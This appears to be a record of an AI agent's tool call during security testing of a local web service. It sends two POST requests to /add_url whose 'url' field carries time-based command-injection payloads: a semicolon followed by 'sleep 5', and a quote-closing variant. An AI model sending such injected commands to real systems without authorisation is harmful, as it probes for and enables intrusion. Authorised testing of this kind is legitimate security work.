# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"cmdi_sleep_semicolon","params":{"form":{"url":"http://127.0.0.1:5003/;sleep 5"},"method":"POST","timeout":25,"url":"http://127.0.0.1:5003/add_url","verbose":true},"reason":"测试分号型命令注入（休眠对照）","tool_name":"do_http_request"},{"identifier":"cmdi_sleep_quote","params":{"form":{"url":"http://127.0.0.1:5003/\";sleep 5;echo \""},"method":"POST","timeout":25,"url":"http://127.0.0.1:5003/add_url","verbose":true},"reason":"测试引号闭合型命令注入（休眠对照）","tool_name":"do_http_request"}],"identifier":"cmdi_sleep_probes"}
```

